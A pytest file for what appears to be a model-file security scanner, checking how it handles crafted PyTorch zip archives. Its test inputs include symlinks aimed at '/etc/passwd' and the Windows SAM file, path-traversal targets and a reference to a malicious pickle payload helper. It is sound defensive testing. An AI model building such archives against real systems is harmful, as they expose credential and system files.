    with zipfile.ZipFile(nested_zip, "w") as archive:
        archive.writestr("payload.txt", "benign")

    zip_path = tmp_path / "multiple_nested.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zipf.writestr("archive/first.zip", nested_zip.read_bytes())
        zipf.writestr("archive/second.zip", nested_zip.read_bytes())

    nested_scan_calls: list[str] = []

    def scan_nested_member(path: str, config: dict[str, object] | None = None) -> ScanResult:
        del config
        nested_scan_calls.append(path)
        nested_result = ScanResult(scanner_name="zip")
        nested_result.finish(success=True)
        return nested_result

    scanner = PyTorchZipScanner(config={NESTED_SCAN_CALLBACK_CONFIG_KEY: scan_nested_member})

    def fail_after_first_nested_scan() -> None:
        if nested_scan_calls:
            raise TimeoutError("simulated parent deadline")

    monkeypatch.setattr(scanner, "_check_timeout", fail_after_first_nested_scan)

    result = scanner.scan(str(zip_path))

    assert len(nested_scan_calls) == 1
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_scan_timeout" in result.metadata["scan_outcome_reasons"]


def test_pytorch_zip_scanner_small_high_ratio_metadata_stays_clean(tmp_path: Path) -> None:
    """Small repetitive metadata should not fail the compression ratio check."""
    zip_path = create_mock_pytorch_zip(tmp_path / "model.pt")
    with zipfile.ZipFile(zip_path, "a", compression=zipfile.ZIP_DEFLATED) as zipf:
        zipf.writestr("metadata/repetitive.txt", "A" * 16384)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    ratio_failures = [
        check
        for check in result.checks
        if check.name == "Compression Ratio Check" and check.status == CheckStatus.FAILED
    ]
    assert ratio_failures == []
    assert not [
        issue
        for issue in result.issues
        if "compression ratio" in issue.message.lower()
        and issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
    ]
    ratio_successes = [
        check
        for check in result.checks
        if check.name == "Compression Ratio Check" and check.status == CheckStatus.PASSED
    ]
    assert len(ratio_successes) == 1
    assert ratio_successes[0].details["min_uncompressed_size"] == 1024 * 1024


def test_pytorch_zip_scanner_compression_ratio_passes(tmp_path):
    """Test that scanner passes when compression ratio is within limits."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        # Random-ish data doesn't compress well
        data = pickle.dumps({"weights": list(range(1000))})
        zipf.writestr("data.pkl", data)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    # Should pass compression check - look for passed checks about compression
    ratio_checks = [c for c in result.checks if "compression" in c.name.lower()]
    assert len(ratio_checks) > 0
    assert all(c.status == CheckStatus.PASSED for c in ratio_checks)


@pytest.mark.parametrize(
    ("link_name", "target", "message_fragment", "target_class"),
    [
        ("models/link", "../../outside.bin", "resolves outside extraction directory", "external"),
        ("models/link", "..\\..\\outside.bin", "resolves outside extraction directory", "external"),
        ("models/link", "/tmp/outside-model.bin", "resolves outside extraction directory", "external"),
        ("models/link", "\\\\server\\share\\model.bin", "resolves outside extraction directory", "external"),
        ("models/link", "/etc/passwd", "points to critical system path", "critical_system_path"),
        ("models/link", "/tmp/../etc/passwd", "points to critical system path", "critical_system_path"),
        ("models/link", "/etc/../tmp/benign", "resolves outside extraction directory", "external"),
        ("models/link", "C:\\Windows\\System32\\config\\SAM", "points to critical system path", "critical_system_path"),
        ("models/link", "NUL", "reserved Windows device name", "invalid"),
        ("models/link", "safe/NUL.txt", "reserved Windows device name", "invalid"),
        ("models/link", "COM1.log", "reserved Windows device name", "invalid"),
        ("models/link", "safe/LPT\u00b2.txt", "reserved Windows device name", "invalid"),
    ],
)
def test_pytorch_zip_symlink_unsafe_targets_are_critical(
    tmp_path: Path,
    link_name: str,
    target: str,
    message_fragment: str,
    target_class: str,
) -> None:
    zip_path = tmp_path / "unsafe-link-target.pt"
    _write_pytorch_zip_with_symlink(zip_path, link_name, target)

    result = PyTorchZipScanner().scan(str(zip_path))

    assert result.success is False
    symlink_checks = [
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == link_name
    ]
    assert len(symlink_checks) == 1
    assert symlink_checks[0].status == CheckStatus.FAILED
    assert symlink_checks[0].severity == IssueSeverity.CRITICAL
    expected_rule_code = "S408" if target_class == "critical_system_path" else "S406"
    assert symlink_checks[0].rule_code == expected_rule_code
    assert message_fragment in symlink_checks[0].message
    assert symlink_checks[0].details == {
        "entry": link_name,
        "target": target,
        "target_class": target_class,
    }


def test_pytorch_zip_symlink_parent_near_match_inside_archive_is_safe(tmp_path: Path) -> None:
    zip_path = tmp_path / "safe-parent-target.pt"
    _write_pytorch_zip_with_symlink(zip_path, "models/link", "safe/../target.bin")

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_checks = [
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/link"
    ]
    assert len(symlink_checks) == 1
    assert symlink_checks[0].status == CheckStatus.PASSED
    assert symlink_checks[0].details == {
        "entry": "models/link",
        "target": "safe/../target.bin",
        "target_class": "safe",
    }
    assert not any(check.rule_code in {"S406", "S408"} for check in result.checks)
    assert not any(issue.rule_code in {"S406", "S408"} for issue in result.issues)


@pytest.mark.parametrize("target", ["NULL", "COM10", "NUL-file", "safe/COM0.txt", "safe/LPT4-file"])
def test_pytorch_zip_symlink_windows_device_near_matches_are_safe(tmp_path: Path, target: str) -> None:
    zip_path = tmp_path / "safe-windows-device-near-match.pt"
    _write_pytorch_zip_with_symlink(zip_path, "models/link", target)

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/link"
    )
    assert symlink_check.status == CheckStatus.PASSED
    assert symlink_check.details == {
        "entry": "models/link",
        "target": target,
        "target_class": "safe",
    }
    assert not any(issue.rule_code in {"S406", "S408"} for issue in result.issues)


def test_pytorch_zip_symlink_parent_target_inside_archive_root_is_safe(tmp_path: Path) -> None:
    zip_path = tmp_path / "safe-parent-directory-target.pt"
    _write_pytorch_zip_with_symlink(zip_path, "models/link", "../target.bin")

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/link"
    )
    assert symlink_check.status == CheckStatus.PASSED
    assert symlink_check.details["target_class"] == "safe"
    assert not any(issue.rule_code in {"S406", "S408"} for issue in result.issues)


def test_pytorch_zip_dos_creator_does_not_treat_unix_mode_bits_as_symlink(tmp_path: Path) -> None:
    zip_path = tmp_path / "dos-creator-mode-bits.pt"
    with zipfile.ZipFile(zip_path, "w") as zip_file:
        zip_file.writestr("version", "3")
        zip_file.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        ordinary_info = zipfile.ZipInfo("models/ordinary.bin")
        ordinary_info.create_system = 0
        ordinary_info.external_attr = (stat.S_IFLNK | 0o777) << 16
        zip_file.writestr(ordinary_info, b"ordinary data")

    result = PyTorchZipScanner().scan(str(zip_path))

    assert not any(
        check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/ordinary.bin"
        for check in result.checks
    )
    assert not any(check.rule_code in {"S406", "S408"} for check in result.checks)
    assert not any(issue.rule_code in {"S406", "S408"} for issue in result.issues)


@pytest.mark.parametrize(("target", "reason"), [(b"", "empty"), (b"safe\x00outside", "NUL byte")])
def test_pytorch_zip_symlink_invalid_targets_are_critical(tmp_path: Path, target: bytes, reason: str) -> None:
    zip_path = tmp_path / "invalid-link-target.pt"
    _write_pytorch_zip_with_symlink(zip_path, "models/link", target)

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/link"
    )
    assert symlink_check.status == CheckStatus.FAILED
    assert symlink_check.severity == IssueSeverity.CRITICAL
    assert symlink_check.rule_code == "S406"
    assert reason in symlink_check.message
    assert symlink_check.details["target_class"] == "invalid"


def test_pytorch_zip_symlink_non_utf8_safe_target_is_classified(tmp_path: Path) -> None:
    zip_path = tmp_path / "non-utf8-safe-link-target.pt"
    _write_pytorch_zip_with_symlink(zip_path, "models/link", b"safe-\xff-target")

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/link"
    )
    assert symlink_check.status == CheckStatus.PASSED
    assert symlink_check.rule_code is None
    assert symlink_check.details["target_class"] == "safe"
    assert not any(check.rule_code in {"S406", "S408", "S902"} for check in result.checks)
    assert "pytorch_zip_symlink_target_read_incomplete" not in result.metadata.get("scan_outcome_reasons", [])


def test_pytorch_zip_symlink_non_utf8_external_target_is_critical(tmp_path: Path) -> None:
    zip_path = tmp_path / "non-utf8-external-link-target.pt"
    _write_pytorch_zip_with_symlink(zip_path, "models/link", b"../../outside-\xff")

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/link"
    )
    assert symlink_check.status == CheckStatus.FAILED
    assert symlink_check.severity == IssueSeverity.CRITICAL
    assert symlink_check.rule_code == "S406"
    assert symlink_check.details["target_class"] == "external"
    assert not any(check.rule_code == "S902" for check in result.checks)
    assert "pytorch_zip_symlink_target_read_incomplete" not in result.metadata.get("scan_outcome_reasons", [])


def test_pytorch_zip_symlink_central_sizes_cannot_hide_escaping_suffix(tmp_path: Path) -> None:
    zip_path = tmp_path / "truncated-central-size-link-target.pt"
    link_name = "models/link"
    _write_pytorch_zip_with_symlink(zip_path, link_name, "safe/../../../outside")
    _patch_zip_member_central_target_prefix(zip_path, link_name, b"safe")

    result = PyTorchZipScanner().scan(str(zip_path))

    assert result.success is False
    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == link_name
    )
    assert symlink_check.status == CheckStatus.FAILED
    assert symlink_check.severity == IssueSeverity.CRITICAL
    assert symlink_check.rule_code == "S406"
    assert symlink_check.details["target_class"] == "invalid"


def test_pytorch_zip_symlink_target_evidence_is_bounded(tmp_path: Path) -> None:
    zip_path = tmp_path / "long-link-target.pt"
    target = "../../" + ("secret/" * 300)
    _write_pytorch_zip_with_symlink(zip_path, "models/link", target)

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == "models/link"
    )
    assert symlink_check.status == CheckStatus.FAILED
    assert symlink_check.rule_code == "S406"
    assert len(str(symlink_check.details["target"])) <= 1024


def test_pytorch_zip_symlink_target_at_size_limit_is_safe(tmp_path: Path) -> None:
    zip_path = tmp_path / "maximum-size-link-target.pt"
    target = b"a" * PyTorchZipScanner.MAX_SYMLINK_TARGET_BYTES
    _write_pytorch_zip_with_symlink(zip_path, "models/link", target)

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(check for check in result.checks if check.name == "Symlink Safety Validation")
    assert symlink_check.status == CheckStatus.PASSED
    assert symlink_check.rule_code is None
    assert symlink_check.details["target_class"] == "safe"
    assert not any(check.rule_code in {"S406", "S408", "S902"} for check in result.checks)


def test_pytorch_zip_oversized_symlink_target_is_critical(tmp_path: Path) -> None:
    zip_path = tmp_path / "oversized-link-target.pt"
    target = b"../../outside/" + b"a" * PyTorchZipScanner.MAX_SYMLINK_TARGET_BYTES
    _write_pytorch_zip_with_symlink(zip_path, "models/link", target)

    result = PyTorchZipScanner().scan(str(zip_path))

    assert result.success is False
    symlink_check = next(check for check in result.checks if check.name == "Symlink Safety Validation")
    assert symlink_check.status == CheckStatus.FAILED
    assert symlink_check.severity == IssueSeverity.CRITICAL
    assert symlink_check.rule_code == "S406"
    assert symlink_check.details["target_class"] == "invalid"
    assert len(str(symlink_check.details["target"])) <= 1024
    assert not any(check.rule_code == "S902" for check in result.checks)
    assert "pytorch_zip_symlink_target_read_incomplete" not in result.metadata.get("scan_outcome_reasons", [])


def test_pytorch_zip_symlink_metadata_does_not_skip_pickle_analysis(tmp_path: Path) -> None:
    zip_path = tmp_path / "symlink-marked-data-pickle.pt"
    with zipfile.ZipFile(zip_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3")
        data_info = zipfile.ZipInfo("archive/data.pkl")
        data_info.create_system = 3
        data_info.external_attr = (stat.S_IFLNK | 0o777) << 16
        data_info.compress_type = zipfile.ZIP_STORED
        zip_file.writestr(data_info, _malicious_proto0_system_payload())

    result = PyTorchZipScanner().scan(str(zip_path))

    assert result.success is False
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("pickle_filename") == "archive/data.pkl"
        and "system" in issue.message.lower()
        for issue in result.issues
    )


def test_pytorch_zip_symlink_read_error_redacts_local_header_name(tmp_path: Path) -> None:
    zip_path = tmp_path / "mismatched-symlink-name.pt"
    secret = "SUPERSECRET_TOKEN_123"
    replacement = f"password={secret}".encode()
    central_name = "l" * len(replacement)
    _write_pytorch_zip_with_symlink(zip_path, central_name, "safe-target")
    _patch_zip_member_local_name(zip_path, central_name, replacement)

    result = PyTorchZipScanner().scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == central_name
    )
    assert symlink_check.status == CheckStatus.FAILED
    assert symlink_check.severity == IssueSeverity.CRITICAL
    assert symlink_check.rule_code == "S406"
    assert symlink_check.details["target_class"] == "invalid"
    assert secret not in result.to_json()


def test_pytorch_zip_symlink_rejects_excessive_compressed_input_before_read(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    zip_path = tmp_path / "compressed-input-symlink.pt"
    link_name = "models/link"
    _write_pytorch_zip_with_symlink(zip_path, link_name, "safe-target")
    excessive_size = PyTorchZipScanner.MAX_SYMLINK_TARGET_COMPRESSED_BYTES + 1
    _patch_zip_member_central_compressed_size(zip_path, link_name, excessive_size)
    scanner = PyTorchZipScanner()

    def fail_read(*_args: object, **_kwargs: object) -> tuple[str, bool]:
        raise AssertionError("oversized compressed symlink target must not be opened")

    monkeypatch.setattr(scanner, "_read_symlink_target", fail_read)

    result = scanner.scan(str(zip_path))

    symlink_check = next(
        check
        for check in result.checks
        if check.name == "Symlink Safety Validation" and check.details.get("entry") == link_name
    )
    assert symlink_check.status == CheckStatus.FAILED
    assert symlink_check.severity == IssueSeverity.CRITICAL
    assert symlink_check.rule_code == "S406"
    assert symlink_check.details["target_class"] == "invalid"
    assert symlink_check.details["compressed_size"] == excessive_size


def test_pytorch_zip_scanner_symlink_detection(tmp_path: Path) -> None:
    """Test that scanner detects symlinks in archives."""

    zip_path = tmp_path / "model.pt"

    # Create a ZIP file with a symlink entry
    # Symlinks in ZIP files have external_attr with S_IFLNK flag
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")

        # Create a symlink entry manually
        # The external_attr field encodes the Unix file mode
        # S_IFLNK = 0o120000 (symlink)
        symlink_info = zipfile.ZipInfo("malicious_link")
        symlink_info.create_system = 3
        # Set external attributes to indicate symlink (Unix mode in upper 16 bits)
        symlink_info.external_attr = 0o120777 << 16  # symlink with full permissions
        symlink_info.compress_type = zipfile.ZIP_STORED
        zipf.writestr(symlink_info, "/etc/passwd")

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    symlink_checks = [check for check in result.checks if check.name == "Symlink Safety Validation"]
    assert len(symlink_checks) == 1
    assert symlink_checks[0].status == CheckStatus.FAILED
    assert symlink_checks[0].severity == IssueSeverity.CRITICAL
    assert symlink_checks[0].rule_code == "S408"
    assert symlink_checks[0].details["target_class"] == "critical_system_path"


def test_pytorch_zip_scanner_no_symlinks_passes(tmp_path: Path) -> None:
    """Test that scanner passes when no symlinks are present."""
    zip_path = tmp_path / "model.pt"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        data = pickle.dumps({"weights": [1, 2, 3]})
        zipf.writestr("data.pkl", data)

    scanner = PyTorchZipScanner()
    result = scanner.scan(str(zip_path))

    # Should pass symlink check - look for passed checks about symlinks
    symlink_checks = [c for c in result.checks if "symlink" in c.name.lower()]
    assert len(symlink_checks) > 0
    assert all(c.status == CheckStatus.PASSED for c in symlink_checks)


def test_pytorch_zip_scanner_combined_security_controls(tmp_path: Path) -> None:
    """Test that multiple security controls fire together without interfering."""
    zip_path = tmp_path / "model.pt"
    symlink_target = tmp_path / "combined-target"

    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        # Add a symlink entry before the entry cap, then enough entries to exceed a low limit.
        symlink_info = zipfile.ZipInfo("evil_link")
        symlink_info.create_system = 3
        symlink_info.external_attr = (stat.S_IFLNK | 0o777) << 16
        symlink_info.compress_type = zipfile.ZIP_STORED
        zipf.writestr(symlink_info, str(symlink_target))
        for i in range(12):
            zipf.writestr(f"entry_{i}.txt", "data")

    scanner = PyTorchZipScanner(config={"max_archive_entries": 10})
    result = scanner.scan(str(zip_path))

    # Entry limit should trigger
    entry_issues = [
        i
        for i in result.issues
        if "entries" in i.message.lower() and ("max" in i.message.lower() or "limit" in i.message.lower())
    ]
    assert len(entry_issues) > 0
    assert entry_issues[0].severity == IssueSeverity.WARNING

    # Symlink should also trigger independently
    symlink_issues = [i for i in result.issues if "symlink" in i.message.lower()]
    assert len(symlink_issues) > 0
    assert symlink_issues[0].severity == IssueSeverity.CRITICAL


def test_pytorch_zip_version_extraction_returns_metadata_when_present(monkeypatch: pytest.MonkeyPatch) -> None:
    """The raw extractor should preserve metadata when both sources are present."""
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.5.1")

    detected_version, source = scanner._get_detected_pytorch_version(
        {"pytorch_framework_version": "2.10.0", "pytorch_version_source": "metadata:config.json:pytorch_version"}
    )

    assert detected_version == "2.10.0"
    assert source == "metadata:config.json:pytorch_version"


def test_pytorch_zip_scan_bounds_archive_version_metadata(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "oversized-version.pt"
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("archive/version", b"3" + (b" " * 8))
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))

    monkeypatch.setattr(PyTorchZipScanner, "MAX_VERSION_METADATA_BYTES", 8)
    result = PyTorchZipScanner().scan(str(model_path))

    limit_check = next(check for check in result.checks if check.name == "PyTorch Version Metadata Limit")
    assert result.metadata["pytorch_archive_version"] is None
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert PyTorchZipScanner.VERSION_METADATA_LIMIT_INCONCLUSIVE_REASON in result.metadata["scan_outcome_reasons"]
    assert limit_check.details["zip_entry"] == "archive/version"
    assert limit_check.details["file_size"] == 9
    assert limit_check.details["max_read_bytes"] == 8


def test_pytorch_zip_scan_accepts_archive_version_at_metadata_limit(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "bounded-version.pt"
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("archive/version", b"3" + (b" " * 7))
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))

    monkeypatch.setattr(PyTorchZipScanner, "MAX_VERSION_METADATA_BYTES", 8)
    result = PyTorchZipScanner().scan(str(model_path))

    assert result.metadata["pytorch_archive_version"] == "3"
    assert PyTorchZipScanner.VERSION_METADATA_LIMIT_INCONCLUSIVE_REASON not in result.metadata.get(
        "scan_outcome_reasons", []
    )
    assert not [check for check in result.checks if check.name == "PyTorch Version Metadata Limit"]


def test_pytorch_zip_version_metadata_read_failure_suppresses_fixed_version_claim(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "unreadable-version.pt"
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))

    scanner = PyTorchZipScanner()
    original_read_member_bytes = scanner._read_member_bytes

    def fail_version_probe(*args: Any, **kwargs: Any) -> bytes:
        if kwargs.get("phase") == "version_probe":
            raise OSError("simulated version metadata read failure")
        return original_read_member_bytes(*args, **kwargs)

    monkeypatch.setattr(scanner, "_read_member_bytes", fail_version_probe)
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.10.0")

    result = scanner.scan(str(model_path))

    read_check = next(check for check in result.checks if check.name == "PyTorch Version Metadata Read")
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert PyTorchZipScanner.VERSION_METADATA_READ_INCONCLUSIVE_REASON in result.metadata["scan_outcome_reasons"]
    assert read_check.details["zip_entry"] == "archive/version"
    assert read_check.details["exception_type"] == "OSError"
    assert not [
        check
        for check in result.checks
        if check.name == "CVE-2026-24747 PyTorch Version Check" and check.status == CheckStatus.PASSED
    ]


def test_pytorch_zip_oversized_json_suppresses_fixed_version_claim(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "oversized-version-json.pt"
    metadata = json.dumps({"padding": "x" * 32, "pytorch_version": "2.9.0"}).encode()
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("config.json", metadata)

    monkeypatch.setattr(PyTorchZipScanner, "MAX_VERSION_JSON_BYTES", len(metadata) - 1)
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.10.0")

    result = scanner.scan(str(model_path))

    assert PyTorchZipScanner.VERSION_METADATA_LIMIT_INCONCLUSIVE_REASON in result.metadata["scan_outcome_reasons"]
    assert not [
        check
        for check in result.checks
        if check.name == "CVE-2026-24747 PyTorch Version Check" and check.status == CheckStatus.PASSED
    ]


def test_pytorch_zip_oversized_json_preserves_vulnerable_local_version(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "oversized-version-json-vulnerable-local.pt"
    metadata = json.dumps({"padding": "x" * 32, "pytorch_version": "2.10.0"}).encode()
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        zipf.writestr("config.json", metadata)

    monkeypatch.setattr(PyTorchZipScanner, "MAX_VERSION_JSON_BYTES", len(metadata) - 1)
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.9.0")

    result = scanner.scan(str(model_path))

    failed_checks = [
        check
        for check in result.checks
        if check.name == "CVE-2026-24747 PyTorch Version Check" and check.status == CheckStatus.FAILED
    ]
    assert len(failed_checks) == 1
    assert failed_checks[0].details["detected_pytorch_version"] == "2.9.0"
    assert failed_checks[0].details["pytorch_version_source"] == "local_environment"


@pytest.mark.parametrize("invalid_probe_limit", [0, -1, False, "1024"])
def test_pytorch_zip_version_probe_rejects_invalid_overrides(invalid_probe_limit: object) -> None:
    scanner = PyTorchZipScanner(config={"version_probe_bytes": invalid_probe_limit})

    assert scanner.max_version_probe_bytes == scanner.DEFAULT_VERSION_PICKLE_PROBE_BYTES


def test_pytorch_zip_version_selection_prefers_local_vulnerable_version(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A vulnerable local runtime must override fixed artifact metadata."""
    scanner = PyTorchZipScanner()

    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.5.1")

    detected_version, source = scanner._select_pytorch_version_for_check(
        {"pytorch_framework_version": "2.10.0", "pytorch_version_source": "metadata:config.json:pytorch_version"},
        scanner._is_vulnerable_pytorch_version,
    )

    assert detected_version == "2.5.1"
    assert source == "local_environment"


def test_pytorch_zip_version_selection_uses_local_runtime_when_metadata_is_vulnerable(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Producer metadata must not override the active local runtime."""
    scanner = PyTorchZipScanner()

    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: "2.10.0")

    detected_version, source = scanner._select_pytorch_version_for_check(
        {"pytorch_framework_version": "2.9.0", "pytorch_version_source": "metadata:config.json:pytorch_version"},
        scanner._is_vulnerable_pytorch_version_2026,
    )

    assert detected_version == "2.10.0"
    assert source == "local_environment"


def test_pytorch_zip_version_selection_ignores_metadata_when_torch_unavailable(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Producer metadata is provenance, not active runtime evidence."""
    scanner = PyTorchZipScanner()
    monkeypatch.setattr(scanner, "_get_installed_pytorch_version", lambda: None)

    detected_version, source = scanner._select_pytorch_version_for_check(
        {"pytorch_framework_version": "2.5.1", "pytorch_version_source": "metadata:config.json:pytorch_version"},
        scanner._is_vulnerable_pytorch_version,
    )

    assert detected_version is None
    assert source is None


def test_pytorch_zip_unknown_runtime_emits_skipped_cve_applicability_checks(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = tmp_path / "model.pt"
    with zipfile.ZipFile(model_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1.0, 2.0, 3.0]}))
    scanner = PyTorchZipScanner()
    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: ())

    result = scanner.scan(str(model_path))

    skipped_checks = [
        check
        for check in result.checks
        if check.status == CheckStatus.SKIPPED
        and check.details.get("runtime_cve_applicability") == "unknown"
        and check.details.get("runtime_version_known") is False
    ]
    skipped_cve_ids = {str(check.details["cve_id"]) for check in skipped_checks}
    assert skipped_cve_ids == set(_PYTORCH_RUNTIME_CVE_IDS)
    for check in skipped_checks:
        assert check.severity == IssueSeverity.INFO
        assert check.details["runtime_cve_version_gate"] == "local_environment_only"
        assert check.details["analysis_incomplete"] is True
        assert "scan_outcome_reason" not in check.details
    assert result.success is True
    assert result.metadata.get("scan_outcome") != INCONCLUSIVE_SCAN_OUTCOME
    _assert_no_runtime_pytorch_cve_failures(result, _PYTORCH_RUNTIME_CVE_IDS)


def test_pytorch_zip_unknown_runtime_with_producer_version_fails_closed_and_is_not_cached(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = _create_pytorch_zip_with_framework_version(tmp_path / "model.pt", "2.0.1")
    monkeypatch.setattr(
        PyTorchZipScanner,
        "_resolve_installed_pytorch_version",
        lambda self: (None, None),
    )

    _assert_pytorch_zip_inconclusive_not_cached(
        model_path,
        tmp_path / "unknown-runtime-cache",
        PyTorchZipScanner.RUNTIME_VERSION_UNKNOWN_INCONCLUSIVE_REASON,
        expected_success=False,
        expected_exit_code=2,
    )

    result = PyTorchZipScanner().scan(str(model_path))
    skipped_checks = [
        check
        for check in result.checks
        if check.status == CheckStatus.SKIPPED and check.details.get("runtime_cve_applicability") == "unknown"
    ]
    assert {check.details["cve_id"] for check in skipped_checks} == set(_PYTORCH_RUNTIME_CVE_IDS)
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert PyTorchZipScanner.RUNTIME_VERSION_UNKNOWN_INCONCLUSIVE_REASON in result.metadata["scan_outcome_reasons"]
    for check in skipped_checks:
        assert check.details["producer_pytorch_version"] == "2.0.1"
        assert check.details["producer_pytorch_version_source"] == "metadata:config.json:pytorch_version"
        assert check.details["scan_outcome_reason"] == PyTorchZipScanner.RUNTIME_VERSION_UNKNOWN_INCONCLUSIVE_REASON
    _assert_no_runtime_pytorch_cve_failures(result, _PYTORCH_RUNTIME_CVE_IDS)


def test_get_installed_pytorch_version_returns_none_when_torch_not_installed_without_importing_torch(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Scanner should not import torch while collecting version context."""
    scanner = PyTorchZipScanner()

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: ())
    import_calls = _forbid_torch_import(monkeypatch)

    assert scanner._get_installed_pytorch_version() is None
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_get_installed_pytorch_version_returns_none_when_metadata_unavailable_without_importing_torch(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    scanner = PyTorchZipScanner()

    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(scanner, "_trusted_python_package_roots", lambda: (tmp_path / "site-packages",))
    monkeypatch.setattr(importlib_metadata, "distributions", _unavailable_distributions)
    import_calls = _forbid_torch_import(monkeypatch)

    assert scanner._get_installed_pytorch_version() is None
    assert not any(name == "torch" or name.startswith("torch.") for name in import_calls)


def test_trusted_python_package_roots_ignore_non_importable_site_metadata(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    active_root = tmp_path / "active-site"
    inactive_user_root = tmp_path / "disabled-user-site"
    active_root.mkdir()
    inactive_user_root.mkdir()
    _write_torch_distribution_metadata(inactive_user_root, "2.5.1")

    def fake_sysconfig_path(scheme_key: str, *args: Any, **kwargs: Any) -> str | None:
        del args, kwargs
        return str(active_root) if scheme_key in {"purelib", "platlib"} else None

    scanner = PyTorchZipScanner()
    monkeypatch.delitem(sys.modules, "torch", raising=False)
    monkeypatch.setattr(sys, "path", [str(active_root)])
    monkeypatch.setattr("sysconfig.get_path", fake_sysconfig_path)
    monkeypatch.setattr("site.getsitepackages", lambda: [str(active_root), str(inactive_user_root)])
